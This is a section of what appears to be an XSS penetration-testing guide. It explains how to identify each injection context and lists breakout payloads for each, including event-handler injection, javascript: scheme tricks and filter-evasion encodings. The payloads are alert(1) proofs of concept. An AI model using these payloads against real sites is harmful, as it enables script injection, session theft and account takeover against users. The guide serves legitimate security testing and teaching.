# Injection Contexts & Breakouts

**Before any payload, identify the context.** Read the *raw* HTML/JS where your canary
landed. The context dictates which characters you need and what breakout works. This
is the single highest-leverage skill in XSS.

Probe order: send the canary alone, then test `<`, `>`, `"`, `'`, `` ` ``, `/`, `{`,
`}`, `(`, `)`, `;`, `=`, whitespace — **one at a time** — and record which survive and
how each is encoded. Then choose from below.

---

## Context A — HTML element content (text node)

Your input lands between tags: `<div>HERE</div>`, `<p>HERE</p>`.

- If `<` is not encoded → **inject a fresh tag**. Easiest context.
  ```html
  <svg onload=alert(1)>
  <img src=x onerror=alert(1)>
  <script>alert(1)</script>   <!-- works only if not already inside <script> and not stripped -->
  ```
- ⚑ RCDATA/raw-text elements (`<title>`, `<textarea>`, `<style>`, `<xmp>`,
  `<noscript>`, `<noembed>`, `<iframe>`) treat content literally — you must **close
  the host tag first**:
  ```html
  </title><svg onload=alert(1)>
  </textarea><svg onload=alert(1)>
  </style><svg onload=alert(1)>
  ```

## Context B — HTML attribute value (quoted)

`<input value="HERE">` or `<a title='HERE'>`.

- If the quote survives → **break out of the attribute, then out of the tag**:
  ```html
  "><svg onload=alert(1)>
  '><svg onload=alert(1)>
  ```
- If `<`/`>` are encoded but the **quote** is not → stay inside the tag and **add an
  event handler / attribute**:
  ```html
  " onmouseover="alert(1)
  " autofocus onfocus="alert(1)
  " onfocus="alert(1)" tabindex="1
  ```
  (`autofocus`+`onfocus` fires without user interaction on focusable elements.)
- ⚑ If it's an existing event/URL attribute you may need no breakout at all (see
  Context F and the `javascript:` scheme).

## Context C — HTML attribute value (unquoted)

`<input value=HERE>`.

- A **space** ends the attribute; add your own:
  ```html
  x onmouseover=alert(1)
  x autofocus onfocus=alert(1)
  ```
- ⚑ Browsers also split on tab/newline/formfeed — useful for filter bypass.

## Context D — HTML attribute *name* position

Rare but powerful: your input becomes an attribute *name*. Inject a complete event
attribute:
```html
onfocus=alert(1) autofocus
```

## Context E — inside `<script>` (JS string)

`<script> var x = "HERE"; </script>`.

- Break out of the **string**, then write statements:
  ```js
  ";alert(1);//
  ';alert(1);//
  ```
- If quotes are escaped but **`</script>` is allowed**, close the whole block — the
  HTML parser wins over the JS string:
  ```html
  </script><svg onload=alert(1)>
  ```
  ⚑ This works even inside a JS *string* literal, because the HTML tokenizer scans for
  `</script` before JS parsing. `"<\/script>"` in source is safe; a literal
  `</script>` from your input is not.
- Inside a **template literal** `` `...HERE...` `` you don't even need to break the
  string — just inject `${alert(1)}`.
- If you're inside a single-line `//` comment, prepend a newline (`%0a`) or `*/` to
  escape.

## Context F — URL / scheme context (href, src, action, formaction, etc.)

`<a href="HERE">`, `<iframe src="HERE">`, `<form action="HERE">`.

- Use the `javascript:` scheme:
  ```
  javascript:alert(1)
  ```
- ⚑ Many parsers strip/whitelist schemes; obfuscate (`03` §D):
  ```
  java&Tab;script:alert(1)
  javascript&colon;alert(1)
  java\tscript:alert(1)   (literal tab)
  JaVaScRiPt:alert(1)
  ```
- `<a>` needs a click. Force interaction-free firing with `<iframe src=javascript:…>`,
  `<svg><a xlink:href=…>`, or redirect sinks (`location=`).
- **`srcdoc`** on `<iframe>` is a full HTML context (double-encode inner markup):
  ```html
  <iframe srcdoc="&lt;svg onload=alert(1)&gt;">
  ```

## Context G — inside an HTML comment

`<!-- HERE -->`.

- Close the comment and inject:
  ```html
  --><svg onload=alert(1)>
  ```
- ⚑ Malformed/"incorrectly opened" comments are the seed of several mXSS bypasses
  (`07`).

## Context H — CSS / `<style>` context

`<style> ... HERE ... </style>` or `style="HERE"`.

- Modern browsers do **not** run JS from CSS (no more `expression()` except ancient
  IE), so pure CSS rarely gives script execution. But:
  - Close the style block to reach HTML: `</style><svg onload=alert(1)>`.
  - In a `style` attribute, break out: `"><svg onload=alert(1)>`.
  - **Scriptless exfiltration** via CSS selectors + `url()` is possible even without
    JS (`03` §F) — great under strict CSP.

## Context I — already inside an event handler / JS URL

`<a href="javascript:foo('HERE')">` or `onclick="foo('HERE')"`.

- You're in **nested** JS-in-HTML. Characters may be HTML-decoded *then* JS-parsed.
  Break the JS string and inject; you can often use HTML entities because the
  attribute value is HTML-decoded first:
  ```
  ');alert(1)//
  &#39;);alert(1)//
  ```

## Context J — JSON / JavaScript object reflected into a page

Value reflected into inline JSON that a script consumes, e.g.
`<script>var cfg = {"q":"HERE"};</script>`.

- Break the JSON string and the script: `</script><svg onload=alert(1)>` or
  `"};alert(1);var x={"a":"`.
- If the JSON is served standalone with sniffable/HTML content-type → see `03` §G.

## Context K — SVG / MathML (foreign content)

Inside an inline `<svg>`/`<math>`, HTML parsing rules change (namespaces,
case-sensitive, self-closing). This both enables payloads (`<svg><script>`,
`<svg><animate>`) and is the engine of many sanitizer bypasses (`07`).

---

## Encoding cheat — "which char do I actually need?"

| Context | Must survive to break out |
|---|---|
| HTML text | `<` |
| Quoted attribute | the quote (`"` or `'`) then `<` (or just a space + event handler) |
| Unquoted attribute | space/tab/newline + `=` |
| JS string | the quote (`"`/`'`) or `` ` `` + `;` |
| Template literal | `$` `{` `}` |
| URL attribute | `:` (for `javascript:`) — often no metachars needed |
| HTML comment | `-` `-` `>` |

If the character you need is encoded, jump to `04-waf-and-filter-bypass.md` and
`03-techniques-catalog.md` §D (encoding/obfuscation) for ways around it.
